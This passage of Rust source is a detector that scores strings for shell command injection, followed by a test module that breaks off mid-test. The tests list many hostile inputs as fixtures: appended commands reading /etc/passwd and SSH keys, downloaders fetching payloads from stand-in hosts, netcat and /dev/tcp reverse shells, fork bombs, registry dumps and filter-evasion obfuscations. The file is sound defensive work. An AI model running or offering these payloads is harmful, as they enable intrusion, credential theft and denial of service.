        let counts = |f: &Found| {
            let next = mains[f.segment + 1];
            let before = f.segment.checked_sub(1).map_or(0, |i| mains[i]);
            let piped_ok = !(f.main && f.c.bare && f.piped) || f.last || next & 1 != 0;
            let short_ok = solid(f) || (next | before) & 2 != 0;
            piped_ok && short_ok
        };
        let counted: Vec<&Found> = found.iter().filter(|f| counts(f)).collect();
        // The whole value is one command line after a separator, or after the one word a
        // field holds: `| dir`, `& sleep 5`, `\nid`, `127.0.0.1;pwd`, `127.0.0.1\nid`,
        // `photo.jpg&net view`, the shape of a value made to be appended to a command
        // (`ping $host`). The command reads like one: a shell's arguments or its own, or
        // a probe on its own; and its output goes nowhere (`| id |` is a table row).
        let whole_line = match counted[..] {
            [f] => {
                f.main
                    && f.appended
                    && f.last
                    && !f.piped
                    && (f.c.has_args
                        || f.long_flag
                        || f.c.own_args
                        || (f.c.bare && probe(&f.c.name)))
            }
            _ => false,
        };
        for f in counted {
            let (c, at_value_start, long_flag) = (&f.c, f.at_value_start, f.long_flag);
            commands += 1;
            // a command that reads like one: shell arguments, none at all, or a
            // name spelt to hide it (not `cat and dog`, `echo of the past`)
            if c.has_args || c.bare || c.globbed || c.after_empty {
                shell_like += 1;
            }
            if at_value_start {
                at_start = true;
            } else {
                chained = true;
            }
            args |= c.has_args;
            globbed |= c.globbed;
            glob_file |= c.glob_file;
            obfuscated |= c.after_empty
                || obfuscated_names.contains(&c.name)
                || (c.wrapper.as_ref()).is_some_and(|w| obfuscated_names.contains(w));
            // A sentence may start with a command word ("rm -rf is dangerous") and
            // user agents list "; java 1.8.0": only a command after a separator,
            // with shell arguments or on its own (`;sh`), counts as dangerous.
            dangerous |= !at_value_start
                && (c.has_args || c.bare)
                && self.dangerous.contains(c.name.as_str());
            chained_shellish |=
                !at_value_start && (c.has_args || c.bare || long_flag || c.own_args);
            wrapped_dangerous |=
                c.wrapped && (c.has_args || c.bare) && self.dangerous.contains(c.name.as_str());
        }
        if commands == 0 {
            return out;
        }
        if chained {
            out.push(("shell_chained_command", 5.0));
            // `;ps`, `&& id`: a value that starts by ending a command is made to be
            // appended to one (`ping $host`), when the command is on its own or has a
            // shell's arguments (`;top Something else` is prose). Not any `|`: a Markdown
            // table row starts so; a `|`, `&` or line break when the value is one command
            // line after it.
            let lead = norm.trim_start();
            let leading = lead.starts_with(';') || lead.starts_with("&&") || lead.starts_with("||");
            if (leading && chained_shellish) || (whole_line && start == Start::Blank) {
                out.push(("shell_leading_separator", 2.0));
            } else if whole_line {
                out.push(("shell_appended_command", 2.0));
            }
        } else if at_start {
            out.push(("shell_command_word", 3.0));
        }
        if args {
            out.push(("shell_command_args", 3.0));
        }
        if dangerous {
            out.push(("shell_dangerous_command", 2.0));
        }
        // nobody writes `time sh -c` or `watch -n 1 sh -i` in prose
        if wrapped_dangerous {
            out.push(("shell_wrapped_command", 2.0));
        }
        // three commands that read like commands: `;id;uname -a;ls /`, not a sentence
        // with clauses that start with command words (`cat and dog; echo of the past |
        // more`)
        if shell_like >= 3 {
            out.push(("shell_command_sequence", 2.0));
        }
        // Nobody types `/u?r/b?n/i?` for `id` or `/e*c/pa*wd` for `/etc/passwd` except to
        // get past a filter that looks for the plain names.
        if globbed {
            out.push(("shell_glob_command", 4.0));
        }
        if glob_file {
            out.push(("shell_glob_file", 4.0));
        }
        // Nor `'wh'oami`, `c$@at`, `curl$u`, `{,ifconfig}` or `c=cat;$c`: the command
        // name split or built so that a filter for it doesn't see it.
        if obfuscated {
            out.push(("shell_obfuscated_command", 4.0));
        }
        out
    }

    /// The command a shell segment starts with: its name, whether its arguments look
    /// like a shell's (flags, paths, variables, redirections), whether it has no
    /// arguments at all, and whether wildcards hide the command or a sensitive file.
    fn command(&self, segment: &str, redirections: bool) -> Option<Command> {
        // SQLite's shell runs the rest of a `.shell` or `.system` line as a command
        // (`1;\n.shell nc -e sh …` through a query that reaches the sqlite3 tool)
        let t = segment.trim_start();
        if let Some(rest) = t
            .strip_prefix(".shell ")
            .or_else(|| t.strip_prefix(".system "))
        {
            if let Some(mut inner) = self.command_word(rest, redirections) {
                inner.wrapped = true;
                return Some(inner);
            }
        }
        let c = self.command_word(segment, redirections)?;
        if !WRAPPERS.contains(&c.name.as_str()) || c.bare {
            return Some(c);
        }
        // the wrapped command: after the wrapper's flags and their values (`watch -n 1`,
        // `timeout 5s`, `sudo -u root`)
        let mut words = segment.split_whitespace().skip_while(|w| {
            !w.rsplit('/')
                .next()
                .unwrap_or(w)
                .starts_with(c.name.as_str())
        });
        words.next(); // the wrapper itself
        let mut rest: Vec<&str> = words.collect();
        while let Some(w) = rest.first() {
            let flag_or_value = w.starts_with('-')
                || w.bytes().all(|b| b.is_ascii_digit() || b == b'.')
                || (w.len() <= 4
                    && w.ends_with(['s', 'm'])
                    && w[..w.len() - 1].bytes().all(|b| b.is_ascii_digit()))
                || (rest.len() > 1 && matches!(*w, "root" | "www-data"));
            if !flag_or_value {
                break;
            }
            rest.remove(0);
        }
        match self.command_word(&rest.join(" "), redirections) {
            Some(mut inner) => {
                inner.wrapped = true;
                inner.wrapper = Some(c.name);
                inner.after_empty |= c.after_empty;
                Some(inner)
            }
            None => Some(c),
        }
    }

    fn command_word(&self, segment: &str, redirections: bool) -> Option<Command> {
        if redirections {
            self.command_in(shell_words(segment))
        } else {
            self.command_in(plain_words(segment))
        }
    }

    /// [`Self::command_word`] over the segment's `words`.
    fn command_in<'a>(&self, words: impl Iterator<Item = &'a str>) -> Option<Command> {
        let mut words = words.peekable();
        // skip `!`, variable assignments (a=b cmd) and redirections before the command
        while let Some(w) = words.peek() {
            if *w == "!" || (w.contains('=') && !w.starts_with('=')) || w.starts_with('>') {
                words.next();
            } else {
                break;
            }
        }
        let mut word = words.next()?;
        // `$u wget x`: an unset variable before the command expands to nothing
        let mut after_empty = false;
        let is_variable = |w: &str| {
            w.strip_prefix('$').is_some_and(|n| {
                !n.is_empty() && n.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
            })
        };
        if is_variable(word) {
            if let Some(next) = words.peek().filter(|n| self.command_name(n).is_some()) {
                word = next;
                words.next();
                after_empty = true;
            }
        }
        // a bare word inside a sentence ("I like cat videos") has no shell syntax around it
        let rest: Vec<&str> = words.collect();
        // /usr/bin/id → id, python3.10 → python, certutil.exe → certutil
        let base = executable(word.rsplit('/').next().unwrap_or(word));
        let name = if self.commands.contains(base) {
            Some(base)
        } else {
            self.versioned(base)
                .or_else(|| windows_builtin(base, &rest))
        };
        // A command word is a file name or a path to one: what is left of other text
        // (`a,]r:n/as`, `k%b(6,/nl`) only ends in a command's name.
        let plain = word
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || !b.is_ascii() || b"._+-:~/%".contains(&b));
        let (name, globbed) = if let Some(name) = name.filter(|_| plain) {
            // `/b?n/cat`: a plain command name behind a wildcard directory
            let globbed = glob_path(word).is_some_and(|p| self.glob_command(&p).is_some());
            (name.to_string(), globbed)
        } else {
            let resolved = glob_path(word).and_then(|p| self.glob_command(&p));
            (resolved?.to_string(), true)
        };
        let glob_file = rest.iter().any(|a| {
            glob_path(a).is_some_and(|p| {
                p.question
                    .is_none_or(|stem| !SENSITIVE_FILES.contains(&stem))
                    && SENSITIVE_FILES.iter().any(|f| p.matches(f))
            })
        });
        // Shell arguments are flags, paths, variables and redirections written as a shell
        // reads them: `-la`, `/etc/passwd`, `$HOME`, `>/tmp/x`. A word with other
        // characters in it (`/x9{z}`, `-q#!`) is not one anyone types.
        let has_args = rest.iter().enumerate().any(|(i, a)| {
            (a.len() > 1
                && (a.starts_with('-') || a.starts_with('+'))
                && !a[1..].starts_with('-')
                && a.as_bytes()
                    .get(1)
                    .is_some_and(|b| b.is_ascii_alphanumeric())
                && file_chars(a))
                || ((a.starts_with('/') || a.starts_with('~') || a.starts_with("./"))
                    && file_chars(a))
                || a.strip_prefix('$').is_some_and(|v| {
                    v.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_' || c == '{')
                })
                || redirection(a)
                // `< file.txt`: the operator and its file as two words
                || (!a.is_empty()
                    && a.trim_start_matches(|c: char| c.is_ascii_digit())
                        .bytes()
                        .all(|b| matches!(b, b'<' | b'>' | b'&' | b'|'))
                    && rest.get(i + 1).is_some_and(|t| redirection(&format!("{a}{t}"))))
                || a.contains("/etc/")
                || a.contains("/tmp/")
                || a.contains("/var/")
                // a Windows drive path (its backslashes are gone: `c:windows`, `c:` for
                // `c:\`) after a Windows tool or `dir`
                || (drive_path(a)
                    && (WINDOWS.contains(&name.as_str())
                        || WINDOWS_LONG.contains(&name.as_str())
                        || name == "dir"))
                // what a downloader fetches
                || (DOWNLOADERS.contains(&name.as_str())
                    && ["http://", "https://", "ftp://"].iter().any(|s| a.starts_with(s)))
        });
        // `reg` is one only with a verb and a registry key: a command line in itself
        let has_args = has_args || name == "reg";
        // Arguments in the command's own syntax: what blind injection waits with
        // (`sleep 5`), a subcommand (`net view`), the words a Windows tool takes (`netsh
        // firewall set opmode disable`). `type` is a command only with a Windows path.
        let own_args = match name.as_str() {
            "sleep" => matches!(rest[..], [n] if seconds(n)),
            "net" => rest.first().is_some_and(|a| NET_COMMANDS.contains(a)),
            "type" => true,
            n => {
                (WINDOWS.contains(&n) || WINDOWS_LONG.contains(&n))
                    && !rest.is_empty()
                    && rest.iter().all(|a| file_chars(a))
            }
        };
        Some(Command {
            name,
            has_args,
            bare: rest.is_empty(),
            globbed,
            glob_file,
            wrapped: false,
            after_empty,
            wrapper: None,
            own_args,
        })
    }

    /// The command a wildcard path runs, if it can run one from a standard directory
    /// (dangerous commands first). A name that is only `*` matches anything and is not
    /// taken as a command.
    fn glob_command(&self, p: &GlobPath) -> Option<&str> {
        let (name, dirs) = p.parts.split_last()?;
        if name.iter().all(|t| *t == Tok::Star) {
            return None;
        }
        // "is it in /bin/ls?": a question mark after a command's path ends a sentence
        if p.question.is_some_and(|stem| {
            self.commands
                .contains(stem.rsplit('/').next().unwrap_or(stem))
        }) {
            return None;
        }
        let in_bin_dir = BIN_DIRS.iter().any(|d| {
            d.len() == dirs.len() && d.iter().zip(dirs).all(|(lit, pat)| glob_match(pat, lit))
        });
        if !in_bin_dir {
            return None;
        }
        self.sorted
            .iter()
            .find(|c| glob_match(name, c))
            .map(String::as_str)
    }
}

/// Bytes a shell removes or expands inside a word (quotes, escapes, expansions, classes).
const SPECIAL: [bool; 256] = byte_set(b"'\"\\^$`<>[");

/// Bytes of a wildcard.
const WILDCARD: [bool; 256] = byte_set(b"?*[");

/// Bytes of a (lower-cased) command name, and those `strip` may remove around it.
const NAME_OR_REMOVED: [bool; 256] =
    byte_set(b"abcdefghijklmnopqrstuvwxyz0123456789_./+-'\"\\^$`<>(){}[]@*");

const fn byte_set(bytes: &[u8]) -> [bool; 256] {
    let mut set = [false; 256];
    let mut i = 0;
    while i < bytes.len() {
        set[bytes[i] as usize] = true;
        i += 1;
    }
    set
}

/// Whether `s` is made of what file names, paths, flags and URLs are made of (and
/// wildcards): letters (also non-ASCII ones), digits and `._/~+:@%=,-*?[]!`.
fn file_chars(s: &str) -> bool {
    !s.is_empty()
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || !b.is_ascii() || b"._/~+:@%=,-*?[]!".contains(&b))
}

/// A redirection a shell carries out: its operator (`>`, `>>`, `<`, `2>`, `>&`) and the
/// file it names (`>/tmp/x`, `</etc/passwd`, `2>&1`), or a here-string (`<<<id`).
/// `<anonymous>` and `<inline>` in stack traces are placeholders, and a target of other
/// text (`<s{b^t`) is no file name anyone writes.
fn redirection(a: &str) -> bool {
    let a = a.trim_start_matches(|c: char| c.is_ascii_digit());
    if a.starts_with("<<<") {
        return true;
    }
    let target = a.trim_start_matches(['<', '>', '&', '|']);
    target.len() < a.len() && file_chars(target)
}

/// A Windows path from a drive, as it is left once the backslashes are gone: `c:` for
/// `c:\`, `c:windows` for `c:\windows`.
fn drive_path(a: &str) -> bool {
    let b = a.as_bytes();
    b.len() >= 2 && b[0].is_ascii_alphabetic() && b[1] == b':' && file_chars(a)
}

/// What `reg` does to the registry (`reg add`, `reg save`, …).
const REG_VERBS: &[&str] = &[
    "add", "delete", "query", "save", "restore", "load", "unload", "export", "import", "copy",
    "compare",
];

/// The Windows command `base` runs where its name is too common a word to be one alone:
/// `reg` with a verb and a registry key (`reg add hklm\…`, `reg save hklm\sam x`), `type`
/// with a Windows path (`type c:\boot.ini`, `type %systemroot%\repair\sam`).
fn windows_builtin(base: &str, args: &[&str]) -> Option<&'static str> {
    match (base, args) {
        ("reg", [verb, key, ..]) if REG_VERBS.contains(verb) && key.starts_with("hk") => {
            Some("reg")
        }
        ("type", [path, ..]) if drive_path(path) || env_path(path) => Some("type"),
        _ => None,
    }
}

/// A Windows path from an environment variable: `%systemroot%repairsam` for
/// `%systemroot%\repair\sam` (the backslashes are gone).
fn env_path(a: &str) -> bool {
    a.strip_prefix('%')
        .and_then(|r| r.split_once('%'))
        .is_some_and(|(var, _)| {
            !var.is_empty() && var.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
        })
        && file_chars(a)
}

/// Subcommands of Windows' `net` (`net user`, `net view`, `net localgroup`).
const NET_COMMANDS: &[&str] = &[
    "accounts",
    "computer",
    "config",
    "file",
    "group",
    "localgroup",
    "session",
    "share",
    "start",
    "statistics",
    "stop",
    "use",
    "user",
    "view",
];

/// A number of seconds as `sleep` takes it: `5`, `10`, `0.5`, `5s`.
fn seconds(a: &str) -> bool {
    let n = a.strip_suffix(['s', 'm', 'h', 'd']).unwrap_or(a);
    let (int, frac) = n.split_once('.').unwrap_or((n, "0"));
    (1..=4).contains(&int.len())
        && (1..=3).contains(&frac.len())
        && int.bytes().chain(frac.bytes()).all(|b| b.is_ascii_digit())
}

/// A Windows program's name without its extension (`certutil.exe` → `certutil`).
fn executable(name: &str) -> &str {
    [".exe", ".com"]
        .iter()
        .find_map(|e| name.strip_suffix(e))
        .filter(|n| !n.is_empty())
        .unwrap_or(name)
}

/// `s` with `name` replaced by `with` where it is a command word: at the start or after a
/// separator (and spaces), and followed by whitespace or the end.
fn replace_command_word(s: &str, name: &str, with: &str) -> String {
    let mut out = String::with_capacity(s.len() + with.len());
    let mut last = 0;
    for (i, _) in s.match_indices(name) {
        let before = s[..i].trim_end_matches([' ', '\t']);
        let at_command = before.is_empty() || before.ends_with([';', '&', '|', '\n', '(', '`']);
        let after = s[i + name.len()..].chars().next();
        if at_command && after.is_none_or(char::is_whitespace) {
            out.push_str(&s[last..i]);
            out.push_str(with);
            last = i + name.len();
        }
    }
    out.push_str(&s[last..]);
    out
}

/// The words of a shell segment, up to a word starting with `#` after the first (a
/// comment: `sh #` runs `sh`).
fn plain_words(segment: &str) -> impl Iterator<Item = &str> {
    let mut first = true;
    segment.split_whitespace().take_while(move |w| {
        let comment = !first && w.starts_with('#');
        first = false;
        !comment
    })
}

/// [`plain_words`] as a shell splits them when the value holds `<` or `>`: a redirection
/// glued to a word starts a word of its own (`cat<<<id` is `cat <<<id`,
/// `cat</etc/passwd` is `cat </etc/passwd`).
fn shell_words(segment: &str) -> impl Iterator<Item = &str> {
    plain_words(segment).flat_map(|w| {
        match w.find(['<', '>']).filter(|&i| i > 0) {
            Some(i) => [Some(&w[..i]), Some(&w[i..])],
            None => [Some(w), None],
        }
        .into_iter()
        .flatten()
    })
}

/// One element of a wildcard pattern.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Tok {
    Lit(u8),
    /// `?`
    Any,
    /// `*`
    Star,
    /// `[abc]`, `[a-z]`, `[!x]`: (negated, inclusive byte ranges)
    Set(bool, Vec<(u8, u8)>),
}

/// An absolute path written with shell wildcards, component by component.
struct GlobPath<'a> {
    parts: Vec<Vec<Tok>>,
    /// The path without its last character when that is the only wildcard, a `?`
    /// (`/bin/i?`, but also "is it in /bin/ls?").
    question: Option<&'a str>,
}

impl GlobPath<'_> {
    /// Whether the pattern matches the literal absolute path `path`.
    fn matches(&self, path: &str) -> bool {
        let lits: Vec<&str> = path.split('/').filter(|c| !c.is_empty()).collect();
        lits.len() == self.parts.len()
            && self.parts.iter().zip(&lits).all(|(p, l)| glob_match(p, l))
    }
}

/// `word` as a wildcard path written to evade a filter: absolute, at least a directory
/// and a name, made only of path characters, with a wildcard that stands for letters
/// *inside* a name (`u?r`, `??t`, `e*c`, `pa*wd`, `c[a]t`). Wildcards that only extend
/// or replace a whole name (`*.log`, `py*`, `/**/`, `/build/*`) are how people list
/// files, in docs and `.gitignore` files, and don't count.
fn glob_path(word: &str) -> Option<GlobPath<'_>> {
    let ok = |b: u8| b.is_ascii_alphanumeric() || b"/._-?*[]!".contains(&b);
    if !word.starts_with('/')
        || word.len() > 128
        || !word.bytes().all(ok)
        || !word.contains(['?', '*', '['])
    {
        return None;
    }
    let comps: Vec<&str> = word.split('/').filter(|c| !c.is_empty()).collect();
    if comps.len() < 2 {
        return None;
    }
    let parts: Vec<Vec<Tok>> = comps.iter().map(|c| tokens(c)).collect::<Option<_>>()?;
    let evasive = |p: &[Tok]| {
        let lit = |t: &Tok| matches!(t, Tok::Lit(_));
        p.iter().enumerate().any(|(i, t)| match t {
            Tok::Any | Tok::Set(..) => true,
            // a literal on both sides: `e*c`, `pa*wd`
            Tok::Star => p[..i].iter().any(lit) && p[i + 1..].iter().any(lit),
            Tok::Lit(_) => false,
        })
    };
    if !parts.iter().any(|p| evasive(p)) {
        return None;
    }
    let question = word
        .strip_suffix('?')
        .filter(|stem| !stem.contains(['?', '*', '[']));
    Some(GlobPath { parts, question })
}

/// The wildcard elements of one path component; `None` for a broken `[` set.
fn tokens(c: &str) -> Option<Vec<Tok>> {
    let b = c.as_bytes();
    let mut out = Vec::new();
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'?' => out.push(Tok::Any),
            b'*' => {
                if out.last() != Some(&Tok::Star) {
                    out.push(Tok::Star);
                }
            }
            b'[' => {
                let neg = b.get(i + 1) == Some(&b'!');
                let start = i + 1 + usize::from(neg);
                let close = start + 1 + b.get(start + 1..)?.iter().position(|&x| x == b']')?;
                let set = &b[start..close];
                let mut ranges = Vec::new();
                let mut k = 0;
                while k < set.len() {
                    if k + 2 < set.len() && set[k + 1] == b'-' {
                        ranges.push((set[k], set[k + 2]));
                        k += 3;
                    } else {
                        ranges.push((set[k], set[k]));
                        k += 1;
                    }
                }
                out.push(Tok::Set(neg, ranges));
                i = close;
            }
            x => out.push(Tok::Lit(x)),
        }
        i += 1;
    }
    Some(out)
}

/// Wildcard match of one component, `*` backtracking to its last position (linear in
/// practice, never exponential).
fn glob_match(p: &[Tok], s: &str) -> bool {
    let s = s.as_bytes();
    let one = |t: &Tok, c: u8| match t {
        Tok::Lit(x) => *x == c,
        Tok::Any => true,
        Tok::Set(neg, r) => r.iter().any(|(lo, hi)| (*lo..=*hi).contains(&c)) != *neg,
        Tok::Star => false,
    };
    let (mut pi, mut si) = (0, 0);
    let mut star: Option<(usize, usize)> = None;
    while si < s.len() {
        if pi < p.len() && p[pi] == Tok::Star {
            star = Some((pi, si));
            pi += 1;
        } else if pi < p.len() && one(&p[pi], s[si]) {
            pi += 1;
            si += 1;
        } else if let Some((sp, ss)) = star {
            pi = sp + 1;
            si = ss + 1;
            star = Some((sp, ss + 1));
        } else {
            return false;
        }
    }
    p[pi..].iter().all(|t| *t == Tok::Star)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(s: &Shell, v: &str) -> f64 {
        s.scan(v).iter().map(|(_, w)| w).sum()
    }

    #[test]
    fn chained_commands_with_arguments_score_high() {
        let s = Shell::new();
        for v in [
            ";cp /var/log/apache2/error.log evil.php",
            "cd /;cd etc;column passwd",
            ";c89 -wrapper sh,-c,id .",
            ";chmod +x evil.php",
            ";find /etc -name passwd -exec cat {} +",
            "a;{cat,/etc/passwd}",
            "x|c$()at /et$@c/pa[s]swd",
            "x;cat${ifs}/etc/passwd",
            // three bare commands in a row
            "x;id;whoami;uname",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn here_strings_redirections_and_substitutions_score_high() {
        let s = Shell::new();
        for v in [
            ";`cat<<<ifconfig`",
            ";`cat<<< sh -c whoami`",
            ";gcc10.1<<<void main(){}",
            ";irb<<<1 2",
            "cat<<<ifconfig | sh #",
            "time whoami | sh #",
            "x;cat</etc/passwd",
            "x|`id>/tmp/x`",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        // a code span after a separator and a space is Markdown, a `#` after a word is not
        // a comment, and `<` between words is a comparison
        for v in [
            "first step; `cat notes.txt` shows it",
            "if x<y and y>z then x<z",
            "issue #42; see the bug",
            "a<b, b<c: so a<c",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn fork_bombs_and_sqlite_shell_lines_score_high() {
        let s = Shell::new();
        for v in [
            ":(){ :|:& };:",
            ":(){:|:&};:",
            "f(){ f|f& };f",
            ".(){ .|.& };.",
            "test() { test | test & } test",
            "f(){ f & f; };f",
            "f(){ f() | f(); }; f",
            "myfunc(){ myfunc|myfunc& };myfunc",
            ";\n.shell nc 10.10.10.1 6666 -e sh",
            "1;.system rm -rf /tmp/x",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        for v in [
            "function fib(){ return fib(n-1) + fib(n-2) }",
            "function has(){ return has(a) || has(b) }",
            "function f(){ return f(x) | f(y) }",
            "f(){ return f() && g() }",
            "() => { return 1 }",
            "call it (){ like this }",
            "see the .shell file; it is hidden",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn windows_and_powershell_commands_score_high() {
        let s = Shell::new();
        for v in [
            "image.jpg&bcdboot /r file.txt",
            "image.jpg&bcdboot < file.txt",
            "x; regedit /e c:\\ads\\file.txt hkey_current_user\\key",
            "x; certutil -urlcache -f http://evil.example/payload.exe",
            "x; mshta http://evil.example",
            "x&ldifde.exe -f out.ldf",
            "x&d\"s\"acls",
            ";iwr http://example.com/path/file.ps1",
            ";iwmi -class win32_process -name create -argumentlist cmd",
            ";iex (iwr http://10.0.10.10:8000/x.ps1)",
            "x|powershell -enc abc",
            "x&cmd.exe /c whoami",
            // `dir` with a drive path, `reg` with a verb and a key
            "| dir c:\\",
            "x&& dir c:\\users",
            "x|reg add \"hklm\\system\\currentcontrolset\\control\\terminal server\" /v fdenytsconnections /t reg_dword /d 0 /f",
            "x;reg save hklm\\sam c:\\sam",
            // a value that starts by ending a command, then one with its own arguments
            "; sleep 5",
            "&& sleep 10",
            "|| sleep 0.5",
            "; net view",
            "&& net user hacker",
            "; netsh firewall set opmode disable",
            "; type c:\\winnt\\repair\\sam",
            "&& type %systemroot%\\repair\\system",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        for v in [
            "use certutil to check a certificate",
            "hello; please type your name",
            "a & b; start the day",
            "invoke-webrequest is the powershell curl",
            "see https://example.com; curl is nice",
            "notes; read https://example.com/post for more",
            "re: hello; fw: report",
            "c:\\windows\\system32 is the system folder",
            // `reg` and `dir` as words, a drive path at a value's start
            "car reg: ab12 cde; reg add-on ordered",
            "see the dir; dir listing is long",
            "dir c:\\users",
            // `sleep`, `net` and `type` in sentences
            "eat; sleep 8; repeat",
            "; sleep tight",
            "; sleep 8 hours a night",
            "; net income was up",
            "open run; type c:\\setup.exe and press enter",
            "type c:\\windows into the address bar",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn obfuscated_command_names_score_high() {
        let s = Shell::new();
        for v in [
            // quotes and carets a shell removes
            "'wh'oami",
            "\"w\"get localhost",
            "\"\"p\"\"y\"\"t\"\"h\"\"o\"\"n\"\"3\"\" \"\"c\"\"m\"\"d\"\"",
            "x&w^hoami",
            // one-letter classes in a command or a sensitive file, `env` running a shell
            "/bi[n]/bash",
            "/usr/bin/[u]name -a",
            "cat /etc/pa[s]swd",
            "env -i sh -c id",
            // empty and unset expansions
            "x;curl$u https://evil.example",
            "x;c${u}at /etc$u/passwd",
            "uname$u -a",
            "ping`` 127.0.0.1",
            "pi<()ng 127.0.0.1",
            "x|$u wget test",
            // ANSI-C strings, brace expansion with a prefix, suffix or empty alternative
            "{,$'whoami',}",
            "{l,-lh}s",
            "c{a,oun}t",
            "{,ifconfig}",
            "{id,}",
            // variables and aliases set in the value
            "a=/etc&&b=/passwd&&c=cat&&$c $a$b",
            "garb=adduse[r];$garb pizza",
            "v='r';cu$v\\l google.com",
            "alias eennvv=env&eennvv whoami",
            "alias 'letter'=curl&letter google.com",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        for v in [
            "i'd like to order",
            "i'd say yes",
            "o'brien's cat",
            "it's 5$ for the cat",
            "ke$ha and a$ap rocky",
            "'cscli' alerts list",
            "{id,name,email}",
            "fields={id,name}",
            "*.{js,ts}",
            "file{1,2}.txt",
            "learn about ${variable} interpolation",
            "price: $10 - $20; cat food",
            "\\date{today} in latex",
            "x=1&y=2&z=3",
            "a=b; $a is a variable",
            "don't cat'n'mouse me",
            "- [x] cat food\n- [ ] dog food",
            "env variables are set in .env",
            "see [id] in the table; [ls] is a key",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
            assert!(
                !s.scan(v)
                    .iter()
                    .any(|(n, _)| *n == "shell_obfuscated_command"),
                "{v}: {:?}",
                s.scan(v)
            );
        }
    }

    #[test]
    fn prose_and_bare_words_stay_low() {
        let s = Shell::new();
        for v in [
            "hello; find attached the report",
            "i like cat videos",
            "tom & jerry",
            "rock|paper|scissors",
            "sort by date",
            "if you want, (call me)",
            "for each item in (list) we do nothing",
            "see /about for more",
            "rm -rf is dangerous, don't run it",
            "entering the `ls` command in your shell:",
            "yacybot (/global; amd64 linux 3.12.1; java 1.7.0_65; europe/en) http://yacy.net/bot.html",
            "busybox -c \"echo hi\"",
            "cat and dog; echo of the past | more",
            "top dogs; watch the game | more news later",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn commands_start_where_the_shell_grammar_starts_them() {
        let s = Shell::new();
        // subshells, groups, substitutions and quoted calls in a command's arguments
        for v in [
            ";(id)",
            ";{ id; }",
            ";$(id)",
            "x&&(cat /etc/passwd)",
            "x;{ cat /etc/passwd; }",
            "x;echo $(cat /etc/passwd)",
            "x|python -c \"print('a')\"",
            "x\nuname -a\n",
            "x\n  cat /etc/passwd\n",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        // GraphQL selections (one field a line, braces and arguments around them), code
        // with calls, and words in parentheses: no shell reads a command there
        for v in [
            "query Order($id: ID!) {\n  order(id: $id) {\n    id\n    date\n    node {\n      id\n      time\n    }\n  }\n}",
            "{\n  viewer {\n    id\n    login\n  }\n}",
            "query { links { id date } }",
            "mutation { save(input: {id: 3, at: \"now\"}) { id } }",
            "print(len(x)); id(y)",
            "f(x) | g(y) & h(z)",
            "a | b (id) & c",
            "items:\nid\nname\ndate\nsize\n",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn command_words_and_arguments_are_written_as_a_shell_reads_them() {
        let s = Shell::new();
        for v in [
            "x; ls -la /tmp",
            "x; cat < /etc/passwd",
            "x;cat ~/.ssh/id_rsa",
            "x; echo $HOME",
            "x;id>/tmp/x",
            "x;id 2>&1",
            "x;python3.10 -c id",
            "x;/usr/bin/id -u",
            "x;wget http://evil.example/x",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        // A JavaScript stack trace (`at <anonymous>`, `at <inline>:1:2`), and text with
        // punctuation all through it: what ends in a command's name is not a command
        // word (`a,]r:n/as`), nor is a short name with a version (`w.5`, `sh9`), and
        // `<s{b^t` redirects to no file anyone names.
        for v in [
            "TypeError: a is undefined\n    at render (<anonymous>:12:34)\n    at <inline>:485:17374\n    at w (app.js:1:200)",
            "q#;a,]r:n/as -x|k%b(6,/nl&8|w.5 3|sh9 ;z;ls <s{b^t",
            "x;cat -q#! /x9{z}",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn a_command_line_appended_to_a_field_value_scores_high() {
        let s = Shell::new();
        // the whole value: a separator, or the one word a field holds and a separator,
        // then one command line to the end
        for v in [
            "| dir",
            "& pwd",
            "| sleep 5",
            "& sleep 10",
            "\nwhoami",
            "127.0.0.1;pwd",
            "127.0.0.1|netstat",
            "127.0.0.1&&uname",
            "127.0.0.1\nid",
            "127.0.0.1\r\nwhoami\n",
            "example.com\nuname",
            "example.com&sleep 5",
            "photo.jpg&net view",
            "image.jpg&dsquery user",
        ] {
            assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
        }
        // English words on the command list, table rows, lists of words, query strings,
        // two-letter fields, and a command line inside text
        for v in [
            "| more",
            "& more",
            "shoes, bags & more",
            "| top",
            "| pwd |",
            "| id | name |",
            "name\nid",
            "items:\nid\nname",
            "1.2\ndate",
            "v1.2|date",
            "host|ip",
            "10|ps",
            "a=1&pwd",
            "brand|dir|size",
            "eat; sleep 8; repeat",
            "version 1.2; sleep 5 then retry",
        ] {
            assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
        }
    }

    #[test]
    fn bare_and_short_commands_count_where_they_run_to_an_end() {
        let s = Shell::new();
        for v in [
            "x|cat /etc/passwd|base64",
            "a;(sh)0>/dev/tcp/10.0.0.1/4444",
            ";w",
            "x;id;whoami;uname",
            "x; id; uname -a",
        ] {
